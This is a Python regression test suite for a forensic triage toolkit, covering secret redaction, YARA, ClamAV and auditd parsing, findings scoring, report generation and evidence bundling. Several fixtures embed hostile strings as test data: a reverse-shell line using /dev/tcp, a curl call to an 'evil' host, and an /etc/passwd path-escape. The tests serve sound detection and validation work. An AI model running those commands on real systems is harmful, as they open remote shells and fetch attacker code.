#!/usr/bin/env python3
# ==============================================================================
# tests/unit/test_v601_regressions.py — v6.0.1 release regression tests.
# ==============================================================================

from __future__ import annotations

import hashlib
import json
import sys
import tempfile
import unittest
from pathlib import Path

_HERE = Path(__file__).resolve().parent
_MODULES = _HERE.parent.parent / "modules"
if str(_MODULES) not in sys.path:
    sys.path.insert(0, str(_MODULES))
sys.path.insert(0, str(_MODULES.parent / "modules/core"))
sys.path.insert(0, str(_MODULES.parent / "modules/analyzers"))
sys.path.insert(0, str(_MODULES.parent / "modules/intel"))
sys.path.insert(0, str(_MODULES.parent / "modules/reporting"))

from dfir_core import ArtifactStore, _SecretFilter, resolve_in_root, setup_logging  # noqa: E402
from audit_exposed_secrets import run as secrets_run  # noqa: E402
from verify_snapshot_timestamp import (  # noqa: E402
    layer3_anchor_packages, layer5_anachronism,
)
from sigma_export import _stix_iocs  # noqa: E402
from generate_findings_index import (  # noqa: E402
    _clamav_is_real, _signal_score, _structured_confirmed, _structured_counts,
    main as findings_main,
)
from dfir_deep_engine import elf_scan  # noqa: E402
import build_delivery_bundle as bdb  # noqa: E402
import generate_html_report  # noqa: E402
from generate_html_report import _norm_tactic, _validate_links, build  # noqa: E402
from apt_indicators import run as apt_run  # noqa: E402
from verify_run_integrity import _verify_sha256_sidecars  # noqa: E402
from analyze_auditd import _event_command  # noqa: E402
from offline_sbom_cve import check_kev  # noqa: E402
from sigma_export import _retro_hunt_sigma  # noqa: E402


class TestSecretFilter(unittest.TestCase):
    def test_filter_redacts_secret_in_message(self) -> None:
        f = _SecretFilter()
        import logging
        rec = logging.LogRecord("x", logging.INFO, __file__, 1,
                                "api_key=SECRETVALUE123456", None, None)
        self.assertTrue(f.filter(rec))
        self.assertNotIn("SECRETVALUE123456", str(rec.msg))
        self.assertIn("REDACTED", str(rec.msg))

    def test_setup_logging_returns_logger(self) -> None:
        lg = setup_logging()
        self.assertIsNotNone(lg)


class TestAuditExposedSecretsTwoGroup(unittest.TestCase):
    def test_password_assignment_masked(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            env = root / "home/u/.env"
            env.parent.mkdir(parents=True)
            env.write_text('password="MySecretPass123"\n')
            data = secrets_run(root)
            blob = json.dumps(data)
            self.assertNotIn("MySecretPass123", blob)
            self.assertTrue(data["secrets_masked"])

    def test_generic_api_key_masked(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            env = root / "home/u/.env"
            env.parent.mkdir(parents=True)
            env.write_text("api_key=abcdef1234567890\n")
            data = secrets_run(root)
            self.assertNotIn("abcdef1234567890", json.dumps(data))


class TestSnapshotLayer3Logs(unittest.TestCase):
    def test_dpkg_log_install_dates(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            (root / "var/lib/dpkg/status").parent.mkdir(parents=True)
            (root / "var/lib/dpkg/status").write_text("Package: openssl\nVersion: 3.0.11-1\n")
            log = root / "var/log/dpkg.log"
            log.parent.mkdir(parents=True)
            log.write_text("2026-12-01 10:00:00 install openssl:amd64 <none> 3.0.11-1\n")
            r = layer3_anchor_packages(root)
            self.assertTrue(r["found"])
            self.assertIn("openssl", r["install_dates"])
            self.assertIn("openssl", r["versions"])

    def test_changelog_release_dates(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            doc = root / "usr/share/doc/tzdata"
            doc.mkdir(parents=True)
            import gzip
            with gzip.open(doc / "changelog.Debian.gz", "wt", encoding="utf-8") as fh:
                fh.write("tzdata (2026a-1) unstable; urgency=medium\n\n"
                         "  * Update to 2026a release (2026-12-01).\n")
            r = layer3_anchor_packages(root)
            self.assertTrue(r["found"])
            self.assertIn("tzdata", r["install_dates"])

    def test_monotonicity_detects_rollback(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            log = root / "var/log/auth.log"
            log.parent.mkdir(parents=True)
            # timestamps go backwards -> clock rollback
            log.write_text("2026-12-02 10:00:00 login\n2026-12-01 09:00:00 login\n")
            r = layer5_anachronism(root, 1700000000)
            self.assertGreaterEqual(r["rollback_count"], 1)


class TestSigmaStixParsing(unittest.TestCase):
    def test_stix_pattern_extraction(self) -> None:
        bundle = {"objects": [
            {"type": "indicator", "pattern": "[ipv4-addr:value = '8.8.8.8']"},
            {"type": "indicator", "pattern": f"[file:hashes.'SHA-256' = '{'a' * 64}']"},
        ]}
        out = _stix_iocs(bundle)
        self.assertIn("8.8.8.8", out["ipv4"])
        self.assertIn("a" * 64, out["hashes"])


class TestFindingsYaraHeaders(unittest.TestCase):
    def test_yara_headers_not_counted(self) -> None:
        text = ("=== YARA VERSION ===\n"
                "=== LAYER: linux_core ===\n"
                "(missing scripts_webshells.yarc — run sudo ./setup_rules.sh)\n"
                "Credential_Stealer /mnt/root/etc/file\n")
        high, _, _, _ = _structured_counts(Path("/x/yara_builtin_hits.txt"), text)
        self.assertEqual(high, 1)  # only the real match line


class TestHtmlReport(unittest.TestCase):
    def _fake_audit_dir(self) -> Path:
        td = tempfile.TemporaryDirectory()
        self.addCleanup(td.cleanup)
        root = Path(td.name)
        (root / "01_integrity").mkdir(parents=True, exist_ok=True)
        (root / "25_apt_indicators").mkdir(parents=True, exist_ok=True)
        (root / "TRIAGE_SUMMARY.txt").write_text(
            "Case: TEST-1 | Evidence: disk.img | Date (UTC): 2026-12-04\n", encoding="utf-8")
        (root / "FINAL_SUMMARY.txt").write_text("Workflow completed.\n", encoding="utf-8")
        (root / "01_integrity/CHAIN_OF_CUSTODY_VERIFICATION.txt").write_text(
            "Examiner: Tambet Paide <tambet@example.com>\nVERIFICATION: PASS\n", encoding="utf-8")
        (root / "01_integrity/MODULE_EXECUTION_AUDIT.csv").write_text(
            "module,check_name,status,detail\n01,integrity,OK,ok\n", encoding="utf-8")
        (root / "01_integrity/snapshot_exclusions.json").write_text(
            json.dumps({"snapshot_tool": ["raw dd / E01"], "exclusion_files": {}}), encoding="utf-8")
        (root / "01_integrity/snapshot_timestamp_provenance.json").write_text(
            json.dumps({"layers": {"5_null_anachronism": {"anachronism_count": 0, "rollback_count": 0}},
                        "terminus_post_quem_utc": None, "terminus_ante_quem_utc": None}), encoding="utf-8")
        (root / "case_metadata.json").write_text(
            json.dumps({"toolkit_version": "6.0.1", "git_commit": "abc123",
                        "case_id": "TEST-1", "evidence_id": "disk.img",
                        "image_type": "squashfs"}), encoding="utf-8")
        (root / "findings_index.json").write_text(json.dumps({
            "overall_score": 90,
            "severity": "HIGH",
            "findings": [
                {"finding_id": "F-001", "file": "FINAL_SUMMARY.txt",
                 "category": "reverse shells", "severity": "HIGH",
                 "score": 90, "confirmed": True, "attack": ["T1071"]},
                {"finding_id": "F-002", "file": "MISSING_FILE.txt",
                 "category": "suspicious files", "severity": "LOW",
                 "score": 12, "confirmed": False, "attack": []},
            ],
        }), encoding="utf-8")
        return root

    def test_report_has_no_broken_links_and_view_classes(self) -> None:
        root = self._fake_audit_dir()
        report = build(root, "Tambet Paide", "tambet@example.com")
        # The zero-broken-link validator must return an empty list.
        self.assertEqual(_validate_links(report, root), [])
        # Executive/technical toggle classes must be wired to real elements.
        self.assertIn("class='technical'", report)
        self.assertIn("class='zero-result'", report)
        self.assertIn("class='finding-row fp-row'", report)
        self.assertIn("class='mono-log'", report)
        # The CSS rules that make the toggle work must be present.
        self.assertIn(".exec-view .technical{display:none}", report)
        self.assertIn(".exec-view .zero-result{display:none}", report)
        self.assertIn(".exec-view .fp-row{display:none}", report)
        self.assertIn(".exec-view .mono-log{display:none}", report)
        # SEO / cover page / metadata requirements.
        self.assertIn("content='Tambet Paide'", report)
        self.assertIn("F-001", report)
        self.assertIn("What does this mean?", report)
        self.assertIn("Tier 1", report)


class TestCleanSystemScoring(unittest.TestCase):
    def test_clean_text_headers_score_zero(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            (root / "suspicious_files.txt").write_text(
                "SUSPICIOUS / MISPLACED FILE REPORT\nFindings: 0\n", encoding="utf-8")
            (root / "auditd_attack_vectors.txt").write_text(
                "AUDITD ATTACK VECTORS — HIGH=0 MEDIUM=0\n", encoding="utf-8")
            (root / "03_rootkit_scan.txt").write_text(
                "nothing found\n(rkhunter skipped)\n", encoding="utf-8")
            for name in ("suspicious_files.txt", "auditd_attack_vectors.txt",
                         "03_rootkit_scan.txt"):
                score, *_ = _signal_score(root / name)
                self.assertEqual(score, 0, name)

    def test_reverse_shells_confirmed_lines(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            (root / "reverse_shells.json").write_text(
                json.dumps({"confirmed_lines": 1, "suspicious_lines": 2}),
                encoding="utf-8")
            score, high, med, _low, _lines, confirmed, _cat, _conf = _signal_score(
                root / "reverse_shells.json")
            self.assertGreaterEqual(score, 85)
            self.assertTrue(confirmed)
            self.assertEqual(high, 1)
            self.assertEqual(med, 2)


class TestMitreHeatmapKebab(unittest.TestCase):
    def test_kebab_case_tactics_render_heatmap(self) -> None:
        self.assertEqual(_norm_tactic("defense-evasion"), "Defense Evasion")
        self.assertEqual(_norm_tactic("command-and-control"), "Command and Control")
        original = generate_html_report._load_mitre
        generate_html_report._load_mitre = lambda: {
            "T1027": {
                "name": "Obfuscated Files or Information",
                "description": "Obfuscate files or information to evade detection.",
                "tactics": ["defense-evasion", "command-and-control"],
                "platforms": ["Linux"],
            },
        }
        try:
            with tempfile.TemporaryDirectory() as td:
                root = Path(td)
                (root / "TRIAGE_SUMMARY.txt").write_text(
                    "Case: TEST | Evidence: disk.img | Date (UTC): 2026-12-04\n",
                    encoding="utf-8")
                (root / "findings_index.json").write_text(json.dumps({
                    "overall_score": 50,
                    "severity": "HIGH",
                    "findings": [{"finding_id": "F-001", "file": "FINAL_SUMMARY.txt",
                                  "category": "obfuscated scripts", "severity": "HIGH",
                                  "score": 90, "confirmed": False, "attack": ["T1027"]}],
                }), encoding="utf-8")
                report = build(root, "Tambet Paide", "tambet@example.com")
                self.assertIn("<td class='on'", report)
        finally:
            generate_html_report._load_mitre = original


class TestHotfixRegressions(unittest.TestCase):
    def test_rootkit_not_infected_scores_zero(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            clean = root / "03_rootkit_scan.txt"
            clean.write_text("Checking 'basename'... not infected\n", encoding="utf-8")
            self.assertEqual(_signal_score(clean)[0], 0)
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            infected = root / "03_rootkit_scan.txt"
            infected.write_text("Checking 'ls'... INFECTED\n", encoding="utf-8")
            self.assertGreater(_signal_score(infected)[0], 0)

    def test_yara_full_scan_parsed_not_confirmed(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            yara = root / "24_antivirus"
            yara.mkdir(parents=True)
            (yara / "02_yara_full_scan.txt").write_text(
                "ReverseShell_Linux /mnt/root/evil.sh\n"
                "0x4a:$p1: bash -i >& /dev/tcp/10.0.0.1/4444\n", encoding="utf-8")
            data = apt_run(root)
            # The raw reverse-shell string lives in 24_antivirus and must NOT be
            # promoted to a confirmed APT hit by _scan_texts.
            self.assertEqual(data["counts"]["confirmed"], 0)
            # The YARA block was parsed as a heuristic (suspicious) hit.
            self.assertGreaterEqual(data["counts"]["suspicious"], 1)

    def test_resolve_in_root_rebases_absolute_symlink(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            real = root / "usr/share/ca-certificates/mozilla/real.crt"
            real.parent.mkdir(parents=True)
            real.write_text("CERT", encoding="utf-8")
            link = root / "etc/ssl/certs/linked.crt"
            link.parent.mkdir(parents=True)
            link.symlink_to("/usr/share/ca-certificates/mozilla/real.crt")
            resolved = resolve_in_root(root, link)
            self.assertIsNotNone(resolved)
            self.assertEqual(resolved, real)

    def test_resolve_in_root_rejects_host_escape(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            link = root / "escape_link"
            link.symlink_to("../../etc/passwd")
            self.assertIsNone(resolve_in_root(root, link))

    def test_sonar_ci_files_present_and_valid(self) -> None:
        import yaml
        here = Path(__file__).resolve().parent.parent.parent
        props = here / "sonar-project.properties"
        wf = here / ".github/workflows/sonarcloud.yml"
        self.assertTrue(props.is_file(), "sonar-project.properties missing")
        self.assertTrue(wf.is_file(), ".github/workflows/sonarcloud.yml missing")
        data = yaml.safe_load(wf.read_text(encoding="utf-8"))
        # PyYAML (YAML 1.1) parses the workflow key `on` as boolean True.
        self.assertTrue(("on" in data) or (True in data))
        self.assertIn("jobs", data)

    def test_report_metrics_from_24_antivirus(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            (root / "TRIAGE_SUMMARY.txt").write_text(
                "Case: TEST | Evidence: d.img | Date (UTC): 2026-12-04\n", encoding="utf-8")
            (root / "findings_index.json").write_text(
                json.dumps({"overall_score": 0, "severity": "HIGH", "findings": []}),
                encoding="utf-8")
            av = root / "24_antivirus"
            av.mkdir()
            (av / "02_yara_full_scan.txt").write_text(
                "ReverseShell_Linux /mnt/root/a\nWebShell_Linux /mnt/root/b\n", encoding="utf-8")
            (av / "01_clamav_full_scan.txt").write_text(
                "/mnt/root/evil: Win.Trojan.Agent FOUND\n"
                "/mnt/root/pua: Win.PUA.Adware FOUND\n", encoding="utf-8")
            report = build(root, "Tambet Paide", "tambet@example.com")
            self.assertIn("YARA hits (all layers)</td><td class='mono'>2</td>", report)
            self.assertIn("ClamAV hits</td><td class='mono'>1</td>", report)

    def test_timeline_malicious_csv_ignored(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            tl = root / "14_timelines"
            tl.mkdir()
            (tl / "timeline.csv").write_text("a,b,[MALICIOUS] c\n", encoding="utf-8")
            rc = findings_main(["--audit-dir", str(root), "--severity", "HIGH"])
            self.assertEqual(rc, 0)
            idx = json.loads((root / "findings_index.json").read_text(encoding="utf-8"))
            self.assertEqual(idx["findings"], [])

    def test_usr_merge_bin_not_scanned_twice(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            usrbin = root / "usr/bin"
            usrbin.mkdir(parents=True)
            elf = usrbin / "tool"
            elf.write_bytes(b"\x7fELF" + b"\x00" * 64)
            (root / "bin").symlink_to("usr/bin")
            out = root / "out"
            out.mkdir()
            unp, _ent, _rp, _an = elf_scan(
                root, set(), out / "unp.csv", out / "ent.csv", out / "rp.csv", out / "an.csv")
            self.assertEqual(unp, 1)

    def _bundle_fixture(self) -> Path:
        td = tempfile.TemporaryDirectory()
        self.addCleanup(td.cleanup)
        run_dir = Path(td.name)
        (run_dir / "DFIR_REPORT.html").write_text("<html></html>", encoding="utf-8")
        (run_dir / "summary-2026.12.04-dfir-exec.pdf").write_bytes(b"%PDF")
        (run_dir / "summary-2026.12.04-dfir-exec.pdf.sha256").write_text(
            "0" * 64 + "  summary-2026.12.04-dfir-exec.pdf\n", encoding="utf-8")
        audit = run_dir / "forensic_audit_v4_x"
        (audit / "01_integrity").mkdir(parents=True)
        (audit / "01_integrity/CHAIN_OF_CUSTODY_VERIFICATION.txt").write_text("PASS\n", encoding="utf-8")
        (audit / "artifact_triage_vault.zip").write_bytes(b"encrypted")
        (audit / "14_timelines").mkdir(parents=True)
        (audit / "14_timelines/timeline.csv").write_text("t\n", encoding="utf-8")
        (audit / "22_carved_files").mkdir(parents=True)
        (audit / "22_carved_files/carved.bin").write_bytes(b"\x00" * 16)
        (audit / "25_apt_indicators").mkdir(parents=True)
        (audit / "25_apt_indicators/iocs.json").write_text("{}", encoding="utf-8")
        (audit / "case_artifacts.sqlite").write_bytes(b"sqlite")
        big = run_dir / "huge.bin"
        big.write_bytes(b"\x00" * (26 * 1024 * 1024))
        return run_dir

    def test_report_bundle_includes_and_excludes(self) -> None:
        run_dir = self._bundle_fixture()
        zp = bdb.build_report_bundle(run_dir, "CASE", "TS", max_file_mb=25)
        with __import__("zipfile").ZipFile(zp) as zf:
            names = set(zf.namelist())
            self.assertIn("DFIR_REPORT.html", names)
            self.assertIn("forensic_audit_v4_x/01_integrity/CHAIN_OF_CUSTODY_VERIFICATION.txt", names)
            self.assertIn("BUNDLE_MANIFEST.txt", names)
            self.assertFalse(any("artifact_triage_vault.zip" in n for n in names))
            self.assertFalse(any("14_timelines/timeline.csv" in n for n in names))
            self.assertFalse(any("22_carved_files" in n for n in names))
            self.assertFalse(any("huge.bin" in n for n in names))
            manifest = zf.read("BUNDLE_MANIFEST.txt").decode("utf-8")
            self.assertIn("Excluded artifacts", manifest)
            self.assertIn("artifact_triage_vault.zip", manifest)
            self.assertIn("22_carved_files", manifest)

    def test_cert_package_contents_and_sidecars(self) -> None:
        run_dir = self._bundle_fixture()
        zp = bdb.build_cert_package(run_dir, "CASE", "TS")
        with __import__("zipfile").ZipFile(zp) as zf:
            names = set(zf.namelist())
            self.assertTrue(any("artifact_triage_vault.zip" in n for n in names))
            self.assertTrue(any("14_timelines/timeline.csv" in n for n in names))
            self.assertTrue(any("case_artifacts.sqlite" in n for n in names))
            self.assertTrue(any("25_apt_indicators/iocs.json" in n for n in names))
            self.assertIn("CERT_HANDOFF_README.txt", names)
        side = zp.parent / (zp.name + ".sha256")
        side.write_text(f"{bdb.stream_sha256(zp)}  {zp.name}\n", encoding="utf-8")
        results, _skipped = _verify_sha256_sidecars(run_dir)
        self.assertTrue(any(side.name in d for ok, d in results if ok))

    def test_resolve_in_root_intermediate_dir_symlink(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            (root / "run").mkdir()
            (root / "run/foo").write_text("x", encoding="utf-8")
            # Debian-style intermediate symlink: /var/run -> /run
            (root / "var").mkdir()
            (root / "var/run").symlink_to("/run")
            resolved = resolve_in_root(root, "var/run/foo")
            self.assertIsNotNone(resolved)
            self.assertEqual(resolved, (root / "run/foo").resolve())

    def test_resolve_in_root_rejects_parent_escape(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            self.assertIsNone(resolve_in_root(root, "../../etc/passwd"))

    def test_artifact_store_close_checkpoints_wal(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            db = Path(td) / "case_artifacts.sqlite"
            store = ArtifactStore(db)
            store.insert_artifact("F-001", "test", "test", "x", "2026-12-04T00:00:00Z")
            store.close()
            self.assertFalse((Path(str(db) + "-wal")).exists())
            self.assertFalse((Path(str(db) + "-shm")).exists())

    def test_mitre_2026_tactics_normalize(self) -> None:
        self.assertEqual(_norm_tactic("stealth"), "Defense Evasion")
        self.assertEqual(_norm_tactic("defense-evasion"), "Defense Evasion")
        self.assertEqual(_norm_tactic("defense-impairment"), "Defense Evasion")

    def test_clamav_heuristics_not_confirmed(self) -> None:
        self.assertFalse(_clamav_is_real("x: Heuristics.Encrypted.Zip FOUND"))
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            f = root / "01_clamav_full_scan.txt"
            f.write_text("x: Heuristics.Encrypted.Zip FOUND\n", encoding="utf-8")
            score, _h, _m, _l, _n, confirmed, _c, _cf = _signal_score(f)
            self.assertEqual(score, 0)
            self.assertFalse(confirmed)

    def test_malicious_marker_only_in_vt(self) -> None:
        self.assertFalse(_structured_confirmed(Path("random.txt"), "[MALICIOUS]", 0))
        self.assertTrue(_structured_confirmed(Path("virustotal_results.txt"), "[MALICIOUS]", 0))

    def test_physical_location_not_high(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            f = root / "physical_location_artifacts.json"
            f.write_text(json.dumps({"usb_history": [{"a": 1}]}), encoding="utf-8")
            score, high, _m, low, _n, _conf, _c, _cf = _signal_score(f)
            self.assertEqual(high, 0)
            self.assertLess(score, 40)

    def test_auditd_quoted_args_and_proctitle(self) -> None:
        lines = [
            "type=SYSCALL msg=audit(1700000000.123:456): syscall=59",
            'type=EXECVE msg=audit(1700000000.123:456): a0="/usr/bin/curl" a1="http://evil"',
        ]
        exe, args, _cwd, _syscall = _event_command(lines)
        self.assertEqual(exe, "/usr/bin/curl")
        self.assertIn("http://evil", args)

        lines = [
            "type=PROCTITLE msg=audit(1700000000.123:457): proctitle=6375726C002D73002F62696E2F7368",
        ]
        _exe, args, _cwd, _syscall = _event_command(lines)
        self.assertIn("curl", args)

    def test_sbom_vendor_not_false_matched(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            intel = Path(td)
            (intel / "cisa_kev.json").write_text(json.dumps({
                "vulnerabilities": [{"cveID": "CVE-2026-1", "product": "Firefox",
                                     "vendorProject": "Mozilla"}],
            }), encoding="utf-8")
            hits = check_kev({"ca-certificates-mozilla": "1.0"}, intel)
            self.assertEqual(hits, [])

    def test_sigma_retro_hunt_ip_hash_selections(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            outdir = root / "25_apt_indicators"
            outdir.mkdir()
            (outdir / "iocs.json").write_text(json.dumps({
                "objects": [
                    {"type": "indicator", "pattern": "[ipv4-addr:value = '8.8.8.8']"},
                    {"type": "indicator", "pattern": f"[file:hashes.'SHA-256' = '{'a' * 64}']"},
                ],
            }), encoding="utf-8")
            sigma = _retro_hunt_sigma(root)
            self.assertIsNotNone(sigma)
            self.assertIn("selection_ip", sigma)
            self.assertIn("selection_hash", sigma)
            self.assertIn("condition: selection_ip or selection_hash", sigma)

    def test_sha256_sidecars_skip_evidence_inventories(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            # Evidence-source inventory: must be SKIPPED, never sha256sum -c'd
            # against the analyst's host filesystem.
            inv = root / "forensic_audit_v4_x" / "02_boot_kernel_efi" / "critical_binaries.sha256"
            inv.parent.mkdir(parents=True)
            inv.write_text("0" * 64 + "  /usr/bin/bash\n", encoding="utf-8")
            # A real PDF sidecar in sha256sum -c format: must be VERIFIED.
            pdf = root / "report-2026.12.04-dfir-full-report_examiner.pdf"
            pdf.write_bytes(b"%PDF-1.4 test\n")
            digest = hashlib.sha256(pdf.read_bytes()).hexdigest()
            sidecar = root / "report-2026.12.04-dfir-full-report_examiner.pdf.sha256"
            sidecar.write_text(f"{digest}  {pdf.name}\n", encoding="utf-8")

            results, skipped = _verify_sha256_sidecars(root)
            self.assertTrue(any("critical_binaries.sha256" in s for s in skipped))
            self.assertTrue(any(d == sidecar.name for ok, d in results if ok))


if __name__ == "__main__":
    unittest.main(verbosity=2)
